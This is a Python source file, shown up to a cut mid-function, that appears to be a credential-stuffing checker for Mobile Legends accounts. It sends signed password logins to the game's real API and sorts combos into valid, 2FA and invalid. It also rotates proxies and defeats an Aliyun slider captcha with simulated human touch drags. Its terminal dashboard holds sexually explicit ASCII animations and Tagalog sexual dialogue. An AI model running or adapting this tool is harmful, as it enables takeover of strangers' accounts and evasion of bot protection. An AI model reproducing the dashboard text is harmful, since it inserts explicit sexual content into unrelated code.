# -*- coding: utf-8 -*-
import argparse
import asyncio
import concurrent.futures
import hashlib
import json
import math
import os
import random
import sys
import threading
import time
import urllib.parse
from collections import deque
from datetime import datetime

from rich import box
from rich.align import Align
from rich.console import Console, Group
from rich.layout import Layout
from rich.live import Live
from rich.panel import Panel
from rich.table import Table

if sys.platform == "win32":
    try:
        asyncio.set_event_loop_policy(asyncio.WindowsProactorEventLoopPolicy())
    except Exception:
        pass

for _stream in (sys.stdout, sys.stderr):
    try:
        _stream.reconfigure(encoding="utf-8", errors="backslashreplace")
    except Exception:
        pass

BASE = os.path.dirname(os.path.abspath(__file__))
if BASE not in sys.path:
    sys.path.insert(0, BASE)

OUTPUT_DIR = os.path.join(BASE, "output")
DEVICES_FILE = os.path.join(BASE, "devices.txt")
PROXY_FILE = os.path.join(BASE, "proxies.txt")
os.makedirs(OUTPUT_DIR, exist_ok=True)

API_URL = os.getenv("MLBB_LOGIN_API", "https://accountmtapi.mobilelegends.com/")
LOGIN_PAGE = "https://mtacc.mobilelegends.com/v3.0/inapp/loginbyemail"
FETCH_HEADERS = {
    "Content-Type": "application/json",
    "Accept": "application/json, text/plain, */*",
    "X-Requested-With": "com.mobile.legends",
    "Referer": LOGIN_PAGE,
    "Origin": "https://mtacc.mobilelegends.com",
}

MAX_RETRIES = 2
RETRY_PAUSE = 0.25
INFO_FETCH_TIMEOUT = 15.0
DO_LOGIN_TIMEOUT = 45.0
PROXY_FAIL_ROTATE_THRESHOLD = 2
PROXY_RELOAD_INTERVAL = 30.0
PROXY_TEST_TIMEOUT = 15
PROXY_TEST_URL = LOGIN_PAGE
BROWSER_LAUNCH_RETRIES = 3

HEADLESS = True
MAX_CONTEXTS = 30
NUM_CONTEXTS = 3
BATCH_RESET_ACCOUNTS = 25
PROXY_ENABLED = False
DEBUG = False

_2FA_CODES = {1086, 1087, 1088, 1089, 1090}

console = Console(force_terminal=True)
_FILE_LOCK = threading.Lock()
_STATS_LOCK = threading.Lock()
_BROWSER_LOCK = asyncio.Lock()
_INFO_EXECUTOR = concurrent.futures.ThreadPoolExecutor(max_workers=12)

try:
    from cloakbrowser import launch_async
    _HAS_BROWSER = True
except ImportError:
    launch_async = None
    _HAS_BROWSER = False

DeviceManager = None
get_player_info = None
lookup_player_data = None
_HAS_INFO = False
_INFO_IMPORT_ERR = ""

try:
    from info import DeviceManager as _DM, get_player_info as _GPI
    DeviceManager = _DM
    get_player_info = _GPI
    _HAS_INFO = True
except Exception as e:
    _INFO_IMPORT_ERR = f"{type(e).__name__}: {e}"

try:
    from lookup import lookup_player_data as _LPD
    lookup_player_data = _LPD
    _HAS_INFO = True
except Exception:
    pass


# ============================================================================
#  COLLECTION TIER
# ============================================================================
COLLECTOR_TIERS = [
    "World", "Mega", "Exalted", "Renowned",
    "Expert", "Seasoned", "Junior", "Amateur",
]
TIER_KEYS = list(COLLECTOR_TIERS) + ["No Tier"]

_STATS = {
    "checked": 0, "valid": 0, "invalid": 0, "2fa": 0, "waf": 0,
    "error": 0, "waf_solved": 0, "browser_resets": 0,
    "proxies": 0, "proxy_working": 0,
}

_COLLECTION_COUNTS = {k: 0 for k in TIER_KEYS}


def inc_stat(key: str, amount: int = 1):
    with _STATS_LOCK:
        _STATS[key] = _STATS.get(key, 0) + amount


def inc_collection(tier_name: str):
    with _STATS_LOCK:
        if tier_name in _COLLECTION_COUNTS:
            _COLLECTION_COUNTS[tier_name] += 1
        else:
            _COLLECTION_COUNTS["No Tier"] += 1


def get_stats_snapshot() -> dict:
    with _STATS_LOCK:
        return dict(_STATS)


def get_collection_snapshot() -> dict:
    with _STATS_LOCK:
        return dict(_COLLECTION_COUNTS)


def _tier_name_from_label(collector_tier: str) -> str:
    if not collector_tier or collector_tier in ("No Tier", "Unknown"):
        return "No Tier"
    first = str(collector_tier).split()[0]
    return first if first in COLLECTOR_TIERS else "No Tier"


# ============================================================================
#  FINAL DASHBOARD — YOUR PYTHON FILES IS READY EDITION
# ============================================================================
_READY_BANNER = [
    "██╗   ██╗ ██████╗ ██╗   ██╗██████╗     ██████╗ ██╗   ██╗████████╗██╗  ██╗ ██████╗ ███╗   ██╗",
    "╚██╗ ██╔╝██╔═══██╗██║   ██║██╔══██╗    ██╔══██╗╚██╗ ██╔╝╚══██╔══╝██║  ██║██╔═══██╗████╗  ██║",
    " ╚████╔╝ ██║   ██║██║   ██║██████╔╝    ██████╔╝ ╚████╔╝    ██║   ███████║██║   ██║██╔██╗ ██║",
    "  ╚██╔╝  ██║   ██║██║   ██║██╔══██╗    ██╔═══╝   ╚██╔╝     ██║   ██╔══██║██║   ██║██║╚██╗██║",
    "   ██║   ╚██████╔╝╚██████╔╝██║  ██║    ██║        ██║      ██║   ██║  ██║╚██████╔╝██║ ╚████║",
    "   ╚═╝    ╚═════╝  ╚═════╝ ╚═╝  ╚═╝    ╚═╝        ╚═╝      ╚═╝   ╚═╝  ╚═╝ ╚═════╝ ╚═╝  ╚═══╝",
]

# Pawala-walang mga salita (may mga tick na lumilitaw, may mga tick na humihina/nawawala)
_INTERMITTENT_WORDS = [
    "~*~  s a r a p . . .   b b y   ~*~",
    "",
    ">>>   d o g g y s t y l e   . . .   f a s t   <<<",
    "   . . .   n a k a h i g a   . . .   ",
    "***   a h h h   s h i t t . . .   ***",
    "",
    "~*~   o h h h . . .   m m m m h h h   ~*~",
    "   . . .   d o n ' t   s t o p   . . .   ",
]

_WOMAN_MOODS = [
    "BABAE (DOGGY): \"Ahhhh... shitt bby... ang bilis... sarap na sarap na ako!!\"",
    "BABAE (DOGGY): \"...ohhh bby... sige pa... bilisan... shitt...\"",
    "BABAE (DOGGY): \"Mmmmhhhh... ahh bby... sarap sobra... huwag kang hihinto!!\"",
    "BABAE (NAKAHIGA): \"Ahhhh... nakahiga na bby... mas malalim... sarap na sarap!!\"",
    "BABAE (NAKAHIGA): \"...ohhh shitt... sarap pag nakahiga bby... ahhhhhh...\"",
    "BABAE (NAKAHIGA): \"Bby... mmmmhhhh... sarap... ohhh... ahh... shitt!!\"",
]

# Malinis at maayos na ASCII frames para sa DoggyStyle at Nakahiga
_INTIMACY_FRAMES = [
    # Frame 0: DOGGYSTYLE — STEADY
    [
        "   [ MODE: DOGGYSTYLE • STEADY ]        \"aahhh... bilis bby... sarap na sarap!!\"    ",
        "                (o‿o)🔥                       (♥‿♥)♥🔥♥                             ",
        "                /| |\\  ====>                  /| |\\                                ",
        "               / | | \\                       / | | \\                               ",
        "                 / \\                           / \\                                 ",
        "   \"shitt ang sikip bby!!\"                \"ohhh ahh bby sarap sobra!!\"              ",
    ],
    # Frame 1: DOGGYSTYLE — FAST
    [
        "   [ MODE: DOGGYSTYLE • FAST ]          \"...shitt bby... bilis...\"                ",
        "                 (o_o)🔥♥                      (♥o♥)🔥🔥♥                            ",
        "                 /| |\\  ====>                  /| |\\                                ",
        "                / | | \\                       / | | \\                               ",
        "                 /   \\                         /   \\                                ",
        "   \"...don't stop bby...\"                 \"...ahhhh ohhh bby...\"                    ",
    ],
    # Frame 2: DOGGYSTYLE — PEAK
    [
        "   [ MODE: DOGGYSTYLE • PEAK ]          \"mmmmhhhh ahh bby sarap na sarap!!\"       ",
        "                (♥‿♥)🔥🔥                      (♥‿♥)♥🔥♥                             ",
        "                /| |\\  ====>                  /| |\\                                ",
        "               / | | \\                       / | | \\                               ",
        "                 / \\                           / \\                                 ",
        "   \"faster bby, shitt!!\"                  \"ahhh shitt bby sarap sobra!!\"             ",
    ],
    # Frame 3: NAKAHIGA — DEEP
    [
        "   [ MODE: NAKAHIGA • DEEP ]            \"ahhh... nakahiga na bby... sarap!!\"      ",
        "                       (o‿o)🔥                                                      ",
        "                       /| |\\                                                         ",
        "         ==============(♥‿♥)♥🔥♥==============                                      ",
        "         _____________________________________                                      ",
        "   \"mas malalim bby, shitt!!\"            \"ohhh ahh bby sarap na sarap!!\"            ",
    ],
    # Frame 4: NAKAHIGA — FAST
    [
        "   [ MODE: NAKAHIGA • FAST ]            \"...shitt bby... nakahiga...\"             ",
        "                        (o_o)🔥🔥                                                    ",
        "                        /| |\\                                                        ",
        "         ===============(♥o♥)♥🔥♥==============                                      ",
        "         _____________________________________                                      ",
        "   \"...sarap mo bby...\"                   \"...ahhhh ohhh...\"                        ",
    ],
    # Frame 5: NAKAHIGA — PEAK
    [
        "   [ MODE: NAKAHIGA • PEAK ]            \"mmmmhhhh sarap na sarap bby!!\"           ",
        "                       (♥‿♥)🔥🔥♥                                                   ",
        "                       /| |\\                                                         ",
        "         ==============(♥‿♥)♥🔥♥==============                                      ",
        "         _____________________________________                                      ",
        "   \"ohhh shitt bby...\"                   \"ahhh shitt bby sarap na sarap!!\"           ",
    ],
]

_MOOD_FX = [
    "♥ 🔥 your python files is ready • DOGGYSTYLE • SARAP NA SARAP • AHHH BBY 🔥 ♥",
    "🔥 ♥ ...ahhh shitt bby... bilis pa bby... your python files is ready... ♥ 🔥",
    "♥ 🔥 your python files is ready • NAKAHIGA • MAS MALALIM • SARAP NA SARAP 🔥 ♥",
    "🔥 ♥ ...mmmmhhhh sarap... ohhh ahh bby... your python files is ready... ♥ 🔥",
]

_GROUND_FX = [
    "♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥",
    "♥♥   your python files is ready   ♥♥   ...sarap na sarap...   ♥♥   shitt bby   ♥♥",
    "♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥",
]


def _fade_phrase(phrase: str, tick: int) -> str:
    """Ginagawang pawala-wala ang mga salita depende sa tick."""
    if not phrase:
        return ""
    mode = tick % 6
    if mode in (0, 2, 4):
        return phrase
    if mode == 1:
        # Pawala ang gitna o dulo, may tuldok-tuldok
        words = phrase.split()
        if len(words) <= 2:
            return f"... {words[0]} ..." if words else ""
        return " ".join(w if i % 2 == 0 else "..." for i, w in enumerate(words))
    if mode == 3:
        # Bahagyang pahapyaw na salita lang ang lumilitaw
        words = phrase.split()
        return "  ".join(w for i, w in enumerate(words) if (i + tick) % 3 == 0)
    # mode == 5: halos wala / nag-aabang muling lumitaw
    return "   . . .   "


class LiveDashboard:
    def __init__(self, total):
        self.total = total
        self.start_time = time.time()
        self.log_queue = deque(maxlen=8)
        self.recent_hits = deque(maxlen=8)
        self.worker_status = {}
        self._tick = 0

    def set_worker_status(self, wid, status):
        self.worker_status[wid] = status

    def add_log(self, msg, style="white"):
        ts = datetime.now().strftime("%H:%M:%S")
        safe_msg = str(msg).replace("[", "\\[")
        self.log_queue.appendleft(f"[dim][{ts}][/dim] [bold yellow]➤[/bold yellow] [{style}]{safe_msg}[/{style}]")

    def add_hit(self, email, role_id, level, skins, rank, tier_vec=None):
        safe_email = str(email).replace("[", "\\[")
        safe_rank = str(rank).replace("[", "\\[")
        tv = tier_vec or [0, 0, 0, 0, 0, 0]
        tier_str = f"[bold magenta]{tv[0]} {tv[1]} {tv[2]} {tv[3]} {tv[4]} {tv[5]}[/bold magenta]"
        self.recent_hits.appendleft(
            f"[bold green]{safe_email}[/bold green] | ID:{role_id} | Lv.{level} | "
            f"Skins:{skins} | Tier:{tier_str} | {safe_rank}"
        )

    def _render_intimacy(self):
        phase = self._tick % len(_INTIMACY_FRAMES)
        scene_frame = _INTIMACY_FRAMES[phase]
        fx_raw = _MOOD_FX[self._tick % len(_MOOD_FX)]
        fx = _fade_phrase(fx_raw, self._tick)

        raw_word = _INTERMITTENT_WORDS[self._tick % len(_INTERMITTENT_WORDS)]
        anim_word = _fade_phrase(raw_word, self._tick + 1)

        woman_raw = _WOMAN_MOODS[phase % len(_WOMAN_MOODS)]
        woman_mood = _fade_phrase(woman_raw, self._tick)

        ground = _GROUND_FX[self._tick % len(_GROUND_FX)]

        word_colors = ["bold bright_red", "bold bright_magenta", "bold bright_yellow", "bold bright_cyan"]
        w_col = word_colors[self._tick % len(word_colors)]
        mode_tag = "DOGGYSTYLE" if phase < 3 else "NAKAHIGA"
        sub_tag = _fade_phrase(f"{mode_tag} • sarap na sarap • your python files is ready • shitt bby", self._tick)

        lines = []
        lines.append(f"[{w_col}]{anim_word}[/{w_col}]")
        lines.append(f"[bold magenta]{fx}[/bold magenta]")

        banner_colors = ["bold red", "bold magenta", "bold yellow", "bold magenta", "bold red", "bold white"]
        for idx, bline in enumerate(_READY_BANNER):
            c = banner_colors[(idx + self._tick) % len(banner_colors)]
            lines.append(f"[{c}]{bline}[/{c}]")

        lines.append(f"[bold bright_yellow]{woman_mood}[/bold bright_yellow]")
        lines.append(f"[bold cyan]✦ {sub_tag} ✦[/bold cyan]")

        for idx, s_line in enumerate(scene_frame):
            if idx == 0 or idx == len(scene_frame) - 1:
                rendered_s = _fade_phrase(s_line, self._tick) if idx == len(scene_frame) - 1 else s_line
                col = "bold bright_yellow"
            elif "♥" in s_line or "🔥" in s_line:
                rendered_s = s_line
                col = "bold bright_red"
            else:
                rendered_s = s_line
                col = "bold white"
            lines.append(f"[{col}]{rendered_s}[/{col}]")

        left_lbl = _fade_phrase("LALAKI (shitt bby)", self._tick)
        mid_lbl = _fade_phrase("♥ SARAP NA SARAP ♥", self._tick + 1)
        right_lbl = _fade_phrase("BABAE (ahhh sarap bby)", self._tick + 2)
        lines.append(
            f"[bold red]◄ {left_lbl} ►[/bold red]   "
            f"[bold magenta]{mid_lbl}[/bold magenta]   "
            f"[bold bright_yellow]◄ {right_lbl} ►[/bold bright_yellow]"
        )
        lines.append(f"[bold magenta]{ground}[/bold magenta]")
        lines.append(f"[{w_col}]{anim_word}[/{w_col}]")
        return "\n".join(lines)

    def render(self):
        snap = get_stats_snapshot()
        checked = snap["checked"]; valid = snap["valid"]
        invalid = snap["invalid"]; tfa = snap["2fa"]
        waf = snap["waf"]; err = snap["error"]
        proxies = snap["proxies"]; proxy_ok = snap["proxy_working"]

        el = max(time.time() - self.start_time, 0.001)
        speed = checked / el
        remaining = max(0, self.total - checked)
        eta = (remaining / speed) if speed > 0 else 0
        pct = (checked / self.total * 100) if self.total else 100.0

        self._tick += 1
        fx = _fade_phrase(_MOOD_FX[self._tick % len(_MOOD_FX)], self._tick)
        anim_word = _fade_phrase(_INTERMITTENT_WORDS[self._tick % len(_INTERMITTENT_WORDS)], self._tick)
        tagline = _fade_phrase("your python files is ready • sarap na sarap • shitt bby", self._tick + 1)

        header = Panel(
            Align.center(
                f"[bold bright_magenta]{anim_word}[/bold bright_magenta]\n"
                "[bold cyan]● ACTIVE[/bold cyan]   "
                f"[bold white]Workers {NUM_CONTEXTS}[/bold white]"
                "               "
                f"[bold yellow]{tagline}[/bold yellow]   "
                f"[dim]{datetime.now().strftime('%H:%M:%S')}[/dim]   "
                f"[bold magenta]{fx}[/bold magenta]"
            ),
            box=box.HEAVY, style="bright_magenta", height=4,
        )

        stats_lines = (
            f"[cyan]Done      [/cyan][white]{checked:>7,} / {self.total:,}[/white]\n"
            f"[cyan]Valid     [/cyan][bold green]{valid:>7,}[/bold green]\n"
            f"[cyan]2FA       [/cyan][bold purple]{tfa:>7,}[/bold purple]\n"
            f"[cyan]Invalid   [/cyan][bold red]{invalid:>7,}[/bold red]\n"
            f"[cyan]Errors    [/cyan][yellow]{err:>7,}[/yellow]"
        )
        stats_panel = Panel(
            stats_lines, title="[bold white]STATS[/bold white]",
            border_style="bright_green", box=box.HEAVY, height=8,
        )

        workers_lines = (
            f"[cyan]Workers   [/cyan][white]{NUM_CONTEXTS}[/white]\n"
            f"[cyan]Queue     [/cyan][white]{remaining:,}[/white]\n"
            f"[cyan]Speed     [/cyan][white]{speed:.1f} c/s[/white]\n"
            f"[cyan]Errors    [/cyan][yellow]{err}[/yellow]\n"
            f"[cyan]Proxies   [/cyan][white]{proxy_ok}/{proxies}[/white]"
        )
        workers_panel = Panel(
            workers_lines, title="[bold white]WORKERS[/bold white]",
            border_style="bright_green", box=box.HEAVY, height=8,
        )

        col = get_collection_snapshot()
        col_lines = "\n".join(
            f"[magenta]{name:<9}[/magenta] [bold white]{col[name]:>7,}[/bold white]"
            for name in TIER_KEYS
        )
        col_panel = Panel(
            col_lines, title="[bold white]COLLECTION TIER[/bold white]",
            border_style="bright_green", box=box.HEAVY,
        )

        left_col = Layout()
        left_col.split_column(
            Layout(stats_panel, size=8),
            Layout(workers_panel, size=8),
            Layout(col_panel),
        )

        bar_width = 30
        filled = min(bar_width, max(0, int(pct / 100 * bar_width)))
        bar = f"[green]{'█' * filled}[/green][dim]{'░' * (bar_width - filled)}[/dim]"
        progress_line = (
            f"[bold white]Progress[/bold white]  "
            f"[bold green]{checked:,}[/bold green] / {self.total:,}   "
            f"[white]{bar}[/white]  {pct:5.1f}%   "
            f"Speed {speed:.1f}/s   Elapsed {int(el // 60):02d}:{int(el % 60):02d}   "
            f"ETA {int(eta // 60):02d}:{int(eta % 60):02d}"
        )
        progress_panel = Panel(
            progress_line, title="[bold white]PROGRESS[/bold white]",
            border_style="bright_green", box=box.HEAVY, height=3,
        )

        log_text = "\n".join(self.log_queue) if self.log_queue else f"[dim]{tagline}... waiting...[/dim]"
        activity_panel = Panel(
            Align.left(log_text),
            title="[bold magenta]♥ ACTIVITY LOG • your python files is ready ♥[/bold magenta]",
            subtitle=f"[bold bright_yellow]{anim_word}[/bold bright_yellow]",
            border_style="bright_magenta",
            box=box.DOUBLE_EDGE,
        )

        intimacy_text = self._render_intimacy()
        intimacy_panel = Panel(
            Align.center(intimacy_text),
            title="[bold bright_red]🔥 your python files is ready • DOGGYSTYLE & NAKAHIGA 🔥[/bold bright_red]",
            border_style="bright_yellow",
            box=box.HEAVY,
            height=27,
        )

        right_col = Layout()
        right_col.split_column(
            Layout(progress_panel, size=3),
            Layout(activity_panel, ratio=1),
            Layout(intimacy_panel, size=27),
        )

        footer = Panel(
            f"[bold bright_yellow]{anim_word}[/bold bright_yellow]\n"
            "[green]● running[/green]        "
            "[dim]Q Quit   P Pause / Resume[/dim]   "
            f"[bold yellow]{tagline}[/bold yellow]   "
            f"[bold magenta]{fx}[/bold magenta]",
            box=box.HEAVY, style="bright_magenta", height=3,
        )

        layout = Layout()
        layout.split_column(
            Layout(header, size=4),
            Layout(name="body", ratio=1),
            Layout(footer, size=3),
        )
        layout["body"].split_row(
            Layout(left_col, ratio=1),
            Layout(right_col, ratio=2),
        )
        return layout


# ============================================================================
#  CRYPTO HELPERS
# ============================================================================
def _md5(t: str) -> str:
    return hashlib.md5(t.encode("utf-8")).hexdigest().lower()


def _waf_sign(op: str, params: dict) -> str:
    p = dict(params)
    p["country"] = ""
    parts = "".join(
        f"{k}={p[k]}&" for k in sorted(p)
        if p[k] is not None and k not in ("only_check", "sms_type")
    )
    return _md5(parts + f"op={op}")


def _make_payload(email: str, password: str) -> str:
    p = {"account": email, "md5pwd": _md5(password)}
    return json.dumps({
        "op": "new_login_pwd",
        "sign": _waf_sign("new_login_pwd", p),
        "params": dict(p, country=""),
        "lang": "en",
    }, separators=(",", ":"))


def _dummy_payload() -> str:
    return _make_payload("waf_probe@example.com", "000000")


def _is_2fa_response(code, msg: str, data: dict, raw_dict: dict) -> bool:
    try:
        code_int = int(code) if code is not None else None
    except (TypeError, ValueError):
        code_int = None
    if code_int in _2FA_CODES:
        return True
    low = (msg or "").lower()
    compact = low.replace(" ", "").replace("_", "")
    if ("needemailcode" in compact
            or ("email" in low and ("code" in low or "verif" in low))
            or data.get("need_email_code") is True
            or raw_dict.get("need_email_code") is True):
        return True
    return False


def classify(text: str):
    if not text:
        return ("waf", {"message": "empty_response"})
    stripped = text.strip()
    if not stripped.startswith("{"):
        low = stripped.lower()
        if "aliyuncaptcha" in low or "slider" in low or "verify" in low:
            return ("waf", {"message": "waf_html_slider"})
        return ("waf", {"message": f"waf_html_{len(stripped)}b"})
    try:
        data = json.loads(stripped)
    except Exception:
        return ("waf", {"message": "json_parse_fail"})
    if not isinstance(data, dict):
        return ("error", {"message": "non_dict_json"})

    code = data.get("code", -999)
    msg = str(data.get("message") or data.get("msg") or "").strip()
    low_msg = msg.lower()
    inner = data.get("data") if isinstance(data.get("data"), dict) else {}

    if code == 0 or str(code) == "0":
        guid = str(inner.get("guid") or data.get("guid") or "").strip()
        sess = str(inner.get("session") or data.get("session") or "").strip()
        if guid or sess:
            out = dict(inner)
            out.setdefault("guid", guid)
            out.setdefault("session", sess)
            role_id = (data.get("app_role_id") or inner.get("app_role_id")
                       or ((inner.get("role") or {}).get("app_role_id")
                           if isinstance(inner.get("role"), dict) else None))
            if role_id and not out.get("app_role_id"):
                out["app_role_id"] = str(role_id)
            return ("valid", out)
        if _is_2fa_response(code, msg, inner, data):
            out = dict(data)
            if guid and not out.get("guid"):
                out["guid"] = guid
            return ("2fa", out)
        return ("error", {"message": msg or "code_0_missing_session"})

    if _is_2fa_response(code, msg, inner, data):
        out = dict(data)
        guid = str(inner.get("guid") or data.get("guid") or "").strip()
        if guid and not out.get("guid"):
            out["guid"] = guid
        return ("2fa", out)

    try:
        code_num = int(code)
    except (TypeError, ValueError):
        code_num = -999

    if code_num in (1005, 3301, 3302):
        return ("invalid", data)
    if code_num in (1013, -2, -1) or "captcha" in low_msg or "waf" in low_msg or "freq" in low_msg:
        return ("waf", data)
    return ("error", {"message": f"{msg or 'unknown'} (code={code})"})


# ============================================================================
#  PROXY UTILITIES
# ============================================================================
def parse_proxy(raw: str):
    try:
        raw = (raw or "").strip()
        if not raw or raw.startswith("#"):
            return None
        if "\t" in raw:
            raw = raw.replace("\t", ":")
        if "://" in raw:
            u = urllib.parse.urlparse(raw)
            scheme = (u.scheme or "").lower()
            if scheme not in ("http", "https", "socks5", "socks5h"):
                return None
            host, port = u.hostname, u.port
            if not host or not port or not (1 <= port <= 65535):
                return None
            proxy = {"server": f"{scheme}://{host}:{port}"}
            if u.username is not None:
                proxy["username"] = urllib.parse.unquote(u.username)
            if u.password is not None:
                proxy["password"] = urllib.parse.unquote(u.password)
            return proxy
        if "@" in raw:
            creds, hostpart = raw.rsplit("@", 1)
            user, pwd = (creds.split(":", 1) + [""])[:2]
            hp = hostpart.split(":")
            if len(hp) != 2:
                return None
            host, portstr = hp
            port = int(portstr)
            if not host or not (1 <= port <= 65535):
                return None
            proxy = {"server": f"http://{host}:{port}"}
            if user: proxy["username"] = user
            if pwd: proxy["password"] = pwd
            return proxy
        parts = raw.split(":")
        if len(parts) == 2:
            host, port = parts[0], int(parts[1])
            if host and 1 <= port <= 65535:
                return {"server": f"http://{host}:{port}"}
        elif len(parts) == 3:
            host, port, user = parts[0], int(parts[1]), parts[2]
            if host and 1 <= port <= 65535:
                return {"server": f"http://{host}:{port}", "username": user}
        elif len(parts) == 4:
            try:
                port_a = int(parts[1])
                if parts[0] and 1 <= port_a <= 65535:
                    return {"server": f"http://{parts[0]}:{port_a}",
                            "username": parts[2], "password": parts[3]}
            except ValueError:
                pass
            try:
                port_b = int(parts[3])
                if parts[2] and 1 <= port_b <= 65535:
                    return {"server": f"http://{parts[2]}:{port_b}",
                            "username": parts[0], "password": parts[1]}
            except ValueError:
                pass
        return None
    except Exception:
        return None


def safe_proxy_str(proxy: dict) -> str:
    if not proxy:
        return "<direct>"
    server = proxy.get("server", "")
    user = proxy.get("username", "")
    if user:
        if "://" in server:
            scheme, rest = server.split("://", 1)
            return f"{scheme}://{user}:***@{rest}"
        return f"{user}:***@{server}"
    return server


def load_proxies(path: str):
    if not os.path.exists(path):
        return []
    lines, seen = [], set()
    try:
        with open(path, "r", encoding="utf-8", errors="ignore") as f:
            for ln in f:
                ln = ln.lstrip("\ufeff").strip()
                if ln and not ln.startswith("#") and ln not in seen:
                    seen.add(ln); lines.append(ln)
    except Exception:
        return []
    return lines


async def test_proxy(proxy: dict, browser) -> bool:
    ctx = None
    try:
        ctx = await browser.new_context(proxy=proxy, ignore_https_errors=True)
        page = await ctx.new_page()
        page.set_default_timeout(PROXY_TEST_TIMEOUT * 1000)
        resp = await page.goto(PROXY_TEST_URL, wait_until="domcontentloaded",
                               timeout=PROXY_TEST_TIMEOUT * 1000)
        return resp is not None and resp.status < 502
    except Exception:
        return False
    finally:
        await _safe_close(ctx)


async def test_proxies(raw_proxies, browser, concurrency=8):
    good, sem, lock = [], asyncio.Semaphore(max(1, concurrency)), asyncio.Lock()

    async def test_one(raw):
        async with sem:
            proxy = parse_proxy(raw)
            if proxy is not None and await test_proxy(proxy, browser):
                async with lock:
                    good.append((raw, proxy))

    await asyncio.gather(*(asyncio.create_task(test_one(r)) for r in raw_proxies),
                         return_exceptions=True)
    return good


class ProxyRotator:
    def __init__(self, proxies: list, proxy_file: str = None):
        self._lock = threading.Lock()
        self._proxy_file = proxy_file
        self._last_reload = time.time()
        self._proxies = list(proxies or [])
        self._idx = 0
        self._bad = set()

    def _reload_from_disk_locked(self, force: bool = False):
        if not self._proxy_file or not os.path.exists(self._proxy_file):
            return
        now = time.time()
        if not force and (now - self._last_reload < PROXY_RELOAD_INTERVAL):
            return
        self._last_reload = now
        fresh, seen_keys = [], set()
        try:
            with open(self._proxy_file, "r", encoding="utf-8", errors="ignore") as f:
                for ln in f:
                    ln = ln.lstrip("\ufeff").strip()
                    if not ln or ln.startswith("#"):
                        continue
                    parsed = parse_proxy(ln)
                    if parsed:
                        key = safe_proxy_str(parsed)
                        if key not in seen_keys:
                            seen_keys.add(key); fresh.append(parsed)
            if fresh:
                self._proxies = fresh
                self._bad = {k for k in self._bad if k in seen_keys}
        except Exception:
            pass

    def next_proxy(self, current=None):
        with self._lock:
            self._reload_from_disk_locked(force=False)
            if not self._proxies:
                return None
            alive = [p for p in self._proxies if safe_proxy_str(p) not in self._bad]
            if not alive:
                self._bad.clear()
                self._reload_from_disk_locked(force=True)
                alive = list(self._proxies)
            if len(alive) > 1 and current is not None:
                cur_key = safe_proxy_str(current)
                candidates = [p for p in alive if safe_proxy_str(p) != cur_key]
                if candidates:
                    alive = candidates
            chosen = alive[self._idx % len(alive)]
            self._idx += 1
            return chosen

    def mark_bad(self, proxy):
        if not proxy:
            return
        with self._lock:
            key = safe_proxy_str(proxy)
            if len(self._proxies) > 1:
                self._bad.add(key)


# ============================================================================
#  SLIDER SOLVER
# ============================================================================
async def _touch(cdp, etype, x, y, keep=False):
    pts = [] if keep else [{
        "x": float(x), "y": float(y), "radiusX": 6, "radiusY": 6,
        "force": 1, "id": 1,
    }]
    try:
        await cdp.send("Input.dispatchTouchEvent", {"type": etype, "touchPoints": pts})
    except Exception:
        pass


async def _human_drag(page, ctx, sx, sy, dist):
    cdp = None
    try:
        cdp = await ctx.new_cdp_session(page)
        R = lambda a, b: a + random.random() * (b - a)
        pts, x = [], 0.0
        ae = dist * R(0.28, 0.40)
        for i in range(2 + int(random.random() * 2)):
            x += R(3, 7) * (1 + i * 0.6)
            if x > ae:
                x = ae; break
            pts.append({"x": x, "d": R(12, 25)})
        nf = 4 + int(random.random() * 4)
        rem = dist - x
        for i in range(nf):
            step = rem / (nf - i) * R(0.8, 1.2)
            if step < 4 or x + step >= dist - 1:
                break
            x += step
            pts.append({"x": x, "d": R(4, 9)})
        pts.append({"x": dist + R(1.5, 4), "d": R(12, 22)})
        pts.append({"x": dist + R(-1, 1), "d": R(10, 18)})
        pts.append({"x": dist, "d": R(5, 10)})
        pts.append({"x": dist, "d": R(5, 10)})

        await _touch(cdp, "touchStart", sx, sy)
        await asyncio.sleep(R(15, 30) / 1000)
        for p in pts:
            prog = min(p["x"] / dist, 1.0) if dist > 0 else 0.0
            wb = 2.6 * math.sin(math.pi * prog)
            dy = wb * 0.3 if p["x"] >= dist else wb * R(0.55, 1.0)
            await _touch(cdp, "touchMove", sx + p["x"], sy + dy + R(-0.4, 0.4))
            await asyncio.sleep(p["d"] / 1000)
        await _touch(cdp, "touchEnd", sx + dist, sy, keep=True)
        return True
    except Exception:
        return False
    finally:
        if cdp is not None:
            try: await cdp.detach()
            except Exception: pass


async def solve_waf(page, ctx):
    if page.is_closed():
        return False
    try:
        has = await page.evaluate(
            "()=>!!document.getElementById('aliyunCaptcha-sliding-slider')")
    except Exception:
        return False
    if not has:
        return True

    await asyncio.sleep(0.25)
    box_info = await page.evaluate("""()=>{
        const s=document.getElementById('aliyunCaptcha-sliding-slider');
        if(!s) return null;
        const r=s.getBoundingClientRect();
        const w=s.closest('#aliyunCaptcha-sliding-wrapper')||s.parentElement;
        const pr=w?w.getBoundingClientRect():r;
        return {x:r.x,y:r.y,w:r.width,h:r.height,mt:pr.width-r.width};
    }""")
    if not box_info or box_info.get("w", 0) <= 5:
        return False

    verify_ok = {"value": False}

    async def on_response(response):
        url = response.url or ""
        if any(k in url for k in ("verify", "slideVerify", "captcha", "_____tmd_____")):
            try:
                text = await response.text()
                if ('"VerifyResult":true' in text or '"success":true' in text
                        or '"Success":true' in text):
                    verify_ok["value"] = True
            except Exception:
                pass

    page.on("response", on_response)
    try:
        sx = box_info["x"] + box_info["w"] / 2
        sy = box_info["y"] + box_info["h"] / 2
        mt = box_info.get("mt")
        dist = float(mt) if (mt and mt > 20) else 280.0
        dist = min(295.0, max(40.0, dist))
        await _human_drag(page, ctx, sx, sy, dist)
        await asyncio.sleep(1.5)
    finally:
        try: page.remove_listener("response", on_response)
        except Exception: pass

    if verify_ok["value"]:
        inc_stat("waf_solved", 1)
        return True
    try:
        still = await page.evaluate(
